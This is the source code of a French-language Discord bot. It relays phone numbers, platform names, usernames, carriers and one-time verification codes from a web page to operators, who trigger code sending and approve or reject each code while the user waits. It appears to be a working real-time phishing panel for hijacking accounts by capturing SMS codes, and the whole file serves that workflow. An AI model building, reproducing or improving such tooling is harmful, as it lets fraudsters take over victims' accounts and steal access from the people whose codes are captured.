const { Client, GatewayIntentBits, EmbedBuilder, ActionRowBuilder, ButtonBuilder, ButtonStyle } = require('discord.js');
const WebSocket = require('ws');

const client = new Client({ intents: [GatewayIntentBits.Guilds, GatewayIntentBits.GuildMessages] });

const token = process.env.DISCORD_TOKEN;
const CHANNEL_ID = process.env.CHANNEL_ID || '1579214760078086165';
const SERVER_URL = process.env.SERVER_URL || 'http://localhost:3000';
const WS_URL = process.env.WS_URL || 'ws://localhost:3000';

let ws = null;
let reconnectTimer = null;

client.on('ready', () => {
  console.log(`✅ Bot connecté en tant que ${client.user.tag}`);
});

function scheduleReconnect() {
  if (reconnectTimer) return;
  reconnectTimer = setTimeout(() => {
    reconnectTimer = null;
    connectWebSocket();
  }, 3000);
}

function connectWebSocket() {
  ws = new WebSocket(WS_URL);

  ws.on('open', () => {
    console.log('✅ WebSocket connecté au serveur');
    ws.send(JSON.stringify({ type: 'register-bot' }));
  });

  ws.on('message', (message) => {
    let data;
    try {
      data = JSON.parse(message.toString());
    } catch (err) {
      console.error('❌ Message WebSocket invalide:', err.message);
      return;
    }

    if (data.type === 'new-number') {
      handleNewNumber(data.phone, data.meta);
    }

    if (data.type === 'code-entered') {
      handleCodeEntered(data.phone, data.code);
    }
  });

  ws.on('error', (err) => {
    console.error('❌ Erreur WebSocket bot:', err.message);
  });

  ws.on('close', () => {
    console.warn('🔌 WebSocket fermé, reconnexion dans 3s...');
    scheduleReconnect();
  });
}

connectWebSocket();

async function handleNewNumber(phoneNumber, meta) {
  console.log(`📱 Nouveau numéro: ${phoneNumber}`);

  try {
    const channel = await client.channels.fetch(CHANNEL_ID);
    const countryLabel = meta?.country === 'BE' ? 'Belgique' : 'France';
    const extraLines = [
      meta?.platform ? `🛍️ **Plateforme** : ${meta.platform}${meta.selection ? ` (${meta.selection})` : ''}` : null,
      meta?.username ? `👤 **Pseudo** : ${meta.username}` : null,
      meta?.operator ? `📡 **Opérateur** : ${meta.operator}` : null,
      `🌍 **Pays** : ${countryLabel}`
    ].filter(Boolean).join('\n');

    const embed = new EmbedBuilder()
      .setColor(0x8b5cf6)
      .setDescription(
        `📱 **NOUVEAU NUMERO**\n` +
        `\`\`\`\n${phoneNumber}\n\`\`\`\n` +
        `⏳ **EN ATTENTE DE CONFIRMATION**\n` +
        `Clique sur **Send Code** pour ouvrir la saisie du code ou sur **Faux Numéro** si le numéro est invalide.\n\n` +
        `${extraLines}\n` +
        `👑 **Modérateur** : ${client.user}\n` +
        `📅 **Date** : ${new Date().toLocaleDateString('fr-FR')}`
      );

    const row = new ActionRowBuilder()
      .addComponents(
        new ButtonBuilder()
          .setCustomId(`send_code_${phoneNumber}`)
          .setLabel('Send Code')
          .setStyle(ButtonStyle.Primary)
          .setEmoji('📧'),
        new ButtonBuilder()
          .setCustomId(`copy_number_${phoneNumber}`)
          .setLabel('Copier le numéro')
          .setStyle(ButtonStyle.Secondary)
          .setEmoji('📋'),
        new ButtonBuilder()
          .setCustomId(`invalid_number_${phoneNumber}`)
          .setLabel('Faux Numéro')
          .setStyle(ButtonStyle.Danger)
          .setEmoji('🚫')
      );

    await channel.send({ embeds: [embed], components: [row] });
    console.log('✅ Message envoyé dans le salon');
  } catch (err) {
    console.error('❌ Erreur handleNewNumber:', err);
  }
}

async function handleCodeEntered(phoneNumber, code) {
  console.log(`🔐 Code saisi: ${code} pour ${phoneNumber}`);

  try {
    const channel = await client.channels.fetch(CHANNEL_ID);

    const embed = new EmbedBuilder()
      .setColor(0xf59e0b)
      .setDescription(
        `🔐 **CODE SAISI PAR L'UTILISATEUR : \`${code}\`**\n\n` +
        `📱 **Numéro** : ${phoneNumber}\n\n` +
        `⏳ **L'utilisateur est sur la page d'attente...**\n` +
        `Valide ou rejette le code ci-dessous.`
      );

    const row = new ActionRowBuilder()
      .addComponents(
        new ButtonBuilder()
          .setCustomId(`valid_code_${phoneNumber}`)
          .setLabel('Valider')
          .setStyle(ButtonStyle.Success)
          .setEmoji('✅'),
        new ButtonBuilder()
          .setCustomId(`invalid_code_${phoneNumber}`)
          .setLabel('Rejeter')
          .setStyle(ButtonStyle.Danger)
          .setEmoji('❌'),
        new ButtonBuilder()
          .setCustomId(`invalid_number_${phoneNumber}`)
          .setLabel('Faux Numéro')
          .setStyle(ButtonStyle.Secondary)
          .setEmoji('🚫')
      );

    await channel.send({ embeds: [embed], components: [row] });
    console.log('✅ Code affiché dans le salon');
  } catch (err) {
    console.error('❌ Erreur handleCodeEntered:', err);
  }
}

const ACTION_PREFIXES = ['send_code_', 'copy_number_', 'valid_code_', 'invalid_code_', 'invalid_number_'];

function parseButtonAction(customId) {
  const prefix = ACTION_PREFIXES.find((p) => customId.startsWith(p));
  if (!prefix) return null;
  return {
    action: prefix.slice(0, -1),
    phoneNumber: customId.slice(prefix.length)
  };
}

const VERIFY_RESULTS = {
  valid_code: {
    result: 'valid',
    color: 0x22c55e,
    text: '✅ **Code VALIDÉ**\nL\'utilisateur est passé à la page de remerciement.'
  },
  invalid_code: {
    result: 'invalid',
    color: 0xef4444,
    text: '❌ **Code REJETÉ**\nL\'utilisateur a été invité à ressaisir un code.'
  },
  invalid_number: {
    result: 'invalid_number',
    color: 0xef4444,
    text: '🚫 **FAUX NUMÉRO**\nL\'utilisateur a été renvoyé pour saisir un bon numéro.'
  }
};

client.on('interactionCreate', async (interaction) => {
  if (!interaction.isButton()) return;

  const parsed = parseButtonAction(interaction.customId);
  if (!parsed) return;

  const { action, phoneNumber } = parsed;

  if (action === 'copy_number') {
    await interaction.reply({
      content: `${phoneNumber}`,
      ephemeral: true
    });
    return;
  }

  if (action === 'send_code') {
    try {
      const response = await fetch(`${SERVER_URL}/send-code?phone=${encodeURIComponent(phoneNumber)}`);
      if (!response.ok) {
        await interaction.reply({ content: `⚠️ Session introuvable pour \`${phoneNumber}\` (l'utilisateur a peut-être fermé la page).`, ephemeral: true });
        return;
      }
    } catch (err) {
      console.error('❌ Erreur send-code:', err);
      await interaction.reply({ content: '❌ Impossible de joindre le serveur.', ephemeral: true });
      return;
    }

    const embed = new EmbedBuilder()
      .setColor(0x22c55e)
      .setDescription(
        `✅ **Page de code ouverte pour \`${phoneNumber}\`**\n\n` +
        `⏳ En attente que l'utilisateur écrive son code...`
      );

    const row = new ActionRowBuilder()
      .addComponents(
        new ButtonBuilder()
          .setCustomId(`send_code_${phoneNumber}`)
          .setLabel('Renvoyer')
          .setStyle(ButtonStyle.Secondary)
          .setEmoji('🔄'),
        new ButtonBuilder()
          .setCustomId(`invalid_number_${phoneNumber}`)
          .setLabel('Faux Numéro')
          .setStyle(ButtonStyle.Danger)
          .setEmoji('🚫')
      );

    await interaction.update({ embeds: [embed], components: [row] });
    return;
  }

  const verifyConfig = VERIFY_RESULTS[action];
  if (!verifyConfig) return;

  try {
    const response = await fetch(
      `${SERVER_URL}/verify-code?phone=${encodeURIComponent(phoneNumber)}&result=${verifyConfig.result}`
    );
    if (!response.ok) {
      await interaction.reply({ content: `⚠️ Session introuvable pour \`${phoneNumber}\` (l'utilisateur a peut-être fermé la page).`, ephemeral: true });
      return;
    }
  } catch (err) {
    console.error('❌ Erreur verify-code:', err);
    await interaction.reply({ content: '❌ Impossible de joindre le serveur.', ephemeral: true });
    return;
  }

  await interaction.update({
    embeds: [new EmbedBuilder().setColor(verifyConfig.color).setDescription(verifyConfig.text)],
    components: []
  });
});

if (!process.env.DISCORD_TOKEN) {
  console.error('❌ DISCORD_TOKEN manquant, bot non démarré');
  process.exit(0);
}

client.login(process.env.DISCORD_TOKEN).catch((err) => {
  console.error('❌ Échec connexion bot Discord:', err);
});